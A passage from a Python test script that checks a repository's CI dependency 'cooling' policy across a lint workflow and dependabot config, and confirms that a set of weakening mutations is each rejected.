  ),
  "lint.yml ci-deps-cooling job removed": lambda c, l, d: (
    c, l.split("  ci-deps-cooling:")[0], d,
  ),
  "lint.yml fetch-depth: 0 removed": lambda c, l, d: (
    c, l.replace("          fetch-depth: 0\n", "          fetch-depth: 1\n", 1), d,
  ),
  "lint.yml cooling script invocation removed": lambda c, l, d: (
    c, l.replace('python3 scripts/ci/check-ci-tool-cooling.py --base "$base"', "true", 1), d,
  ),
  "dependabot pip monitor removed": lambda c, l, d: (
    c, l, d.replace("    directory: /.github/requirements\n", "    directory: /unused\n", 1),
  ),
  "dependabot cooldown reintroduced": lambda c, l, d: (
    c, l, d.replace("    directory: /.github/tools/markdownlint\n", "    directory: /.github/tools/markdownlint\n    cooldown:\n      default-days: 7\n", 1),
  ),
}


def main() -> int:
  root = Path(__file__).resolve().parents[3]
  cooling_src = (root / COOLING_SCRIPT).read_text(encoding="utf-8")
  lint_src = (root / LINT_WORKFLOW).read_text(encoding="utf-8")
  dependabot_src = (root / DEPENDABOT).read_text(encoding="utf-8")

  try:
    check(cooling_src, lint_src, dependabot_src)
  except AssertionError as exc:
    print(f"FAIL: {exc}", file=sys.stderr)
    return 1

  if "--mutation-verify" in sys.argv:
    for label, fn in MUTATIONS.items():
      mc, ml, md = fn(cooling_src, lint_src, dependabot_src)
      assert (mc, ml, md) != (cooling_src, lint_src, dependabot_src), f"mutation {label!r} was a no-op"
      try:
        check(mc, ml, md)
      except AssertionError:
        continue
      print(f"FAIL: mutation not rejected: {label}", file=sys.stderr)
      return 1
    print(f"PASS: R445 CI tool cooling policy + {len(MUTATIONS)} mutations rejected")
    return 0

  print("PASS: R445 CI tool cooling policy")
  return 0


if __name__ == "__main__":
  sys.exit(main())
